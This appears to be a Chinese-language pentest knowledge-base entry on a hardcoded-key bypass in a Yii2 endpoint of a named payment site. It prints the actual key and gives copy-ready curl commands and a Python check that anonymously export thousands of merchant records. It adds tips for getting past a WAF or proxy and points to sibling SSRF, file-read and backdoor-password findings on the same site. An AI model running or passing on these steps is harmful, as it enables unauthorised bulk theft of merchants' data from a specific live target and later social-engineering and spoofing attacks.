# 9Bill（Yii2）/Company/index/get-body-list —— 硬编码静态密钥当唯一门槛，匿名批量导出商户主体

> 同站其他面见：kb#29167（System 模块 beforeAction return true）、kb#28871（/index/ps?pass=god 硬编码口令）、kb#28831（/api/getwebcode SSRF/file 任意读）、kb#28805（YII_DEBUG 路径泄露）。
> 本条是「**硬编码字符串即权限**」这一族里最简单的一发定性。

## 原理
Yii2 控制器里：

```php
// modules/Company/controllers/IndexController.php
public function beforeAction($action) { return true; }   // 跳过 CSRF 与所有鉴权过滤器

public function actionGetBodyList() {
    if (isset($_REQUEST['_']) && $_REQUEST['_'] == 'LZYETUACHNVPWZLGFLJUYICWVHTYUX') {
        $rows = CompanyBody::find()->orderBy(['sort' => SORT_ASC])->asArray()->all();
        echo json_encode($rows); exit;
    } else { echo json_encode([]); exit; }              // 只回 2 字节 "[]"
}
```

唯一「访问控制」就是那串硬编码常量。它不是随机 nonce、不绑定会话、不进 HMAC——
一旦从前端 / 历史流量 / 服务器源码（如本任务经 `file://` 任意读取得的源码）拿到，就等于永久后门密钥。
同文件另有 11 处同款判断（879/944/1288/1378/1453/1512/1543/1584/1628/1685/2176 行），可整族枚举。

## 前置条件
- 无需账号 / Cookie / token（`beforeAction` 直接 `return true`）。
- 需要那串密钥。获取路径按可行性排序：
  1. 服务器源码任意读（Yii2 的 `file://` SSRF / LFI，本任务已有）；
  2. 前端 JS / 历史流量 / 第三方公开仓库 / 报错页；
  3. 若同站有「回显型 SSRF」，直接读 controller 文件（最快）。
- curl 建议 `--http1.1 --noproxy '*'`（该站 HTTP/2 易 PROTOCOL_ERROR，代理会改写响应）。

## 复现（三发三态，缺一不可）
```bash
T='https://9-bill.com'
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'
K='<硬编码密钥>'          # 本实例：见条目变量，勿在前端写死复用

# ① 阴性基线：不带密钥 → 2 字节空数组（证明响应由密钥分支控制）
curl -sS -k --http1.1 --noproxy '*' -A "$UA" -D h1.txt -o r1.body \
  "$T/Company/index/get-body-list"
wc -c < r1.body    # 期望 2（内容 []）

# ② 主证据：带密钥 → 全量商户主体 JSON
curl -sS -k --http1.1 --noproxy '*' -A "$UA" -D h2.txt -o r2.body \
  "$T/Company/index/get-body-list?_=$K"
wc -c < r2.body    # 期望 7 位数（本实例 1264057 字节）
python3 - <<'PY'
import json
d = json.load(open("r2.body"))
print("records:", len(d), "fields:", sorted(d[0].keys()))
from collections import Counter
print(Counter(x.get("type") for x in d))
PY
#   期望 records=4306；fields=['add_time','code','company_addr','company_name','entity_code','id','sort','type','update_time']

# ③ 随机密钥对照：回落 2 字节（证明门槛就是这串值，不是无条件导出）
curl -sS -k --http1.1 --noproxy '*' -A "$UA" -o r3.body \
  "$T/Company/index/get-body-list?_=ZZWRONGKEY000000000000000ZZ"
wc -c < r3.body    # 期望 2
```

判据：**三态互异（2B / 七位数 / 2B）**。只要 ① 与 ③ 都回 2B 而 ② 回大 JSON，结论即成立。

## 判据表
| 现象 | 结论 |
|---|---|
| 不带/错密钥 → 200 / 2B `[]` | 该 action 有密钥分支（不是无条件导出） |
| 带密钥 → 200 / 百万级 JSON 数组 | 旁路成立，批量数据外泄 |
| 任意随机密钥也能拿大 JSON | 不是密钥门槛，而是完全无鉴权（定级更高，但结论改写） |
| 带密钥仍 2B | 密钥已更换 / 该 action 已改语义（换密钥或放弃） |
| 500 + Yii2 调试栈 | YII_DEBUG 误开（顺带拿到绝对路径与源码位置，见 kb#28805） |

## 失败常见原因
1. `_` 参数被 WAF/代理吞掉 → 换 `?_=` 位置或加 `-g`。
2. HTTP/2 打该站易 `PROTOCOL_ERROR` → 加 `--http1.1`。
3. 密钥里含空格/特殊字符时未编码 → 用 `--data-urlencode` 或 `-g` 关通配。
4. 把「响应 200 但 body 为空」当作接口不存在 → 本接口失败是 **2B `[]` 而不是 404**。
5. 只统计「返回了数据」而不做三态对照 → 无法区分「密钥旁路」与「公开接口」。

## 影响与边界（诚实）
- 泄露的是**商户主体台账**（公司名 / 注册地址 / 渠道编码 / 类型 account|op），属客户与渠道侧敏感数据，
  可直接用于后续社工、商户号撞库、伪造回调主体。
- 未做：未批量落盘明文、未遍历其余 11 处同款分支、未尝试写入。本轮只统计条数与字段名。
- 定 high：单发即全量导出、无需任何账号；未到 critical 是因为未直接拿到资金或管理员会话。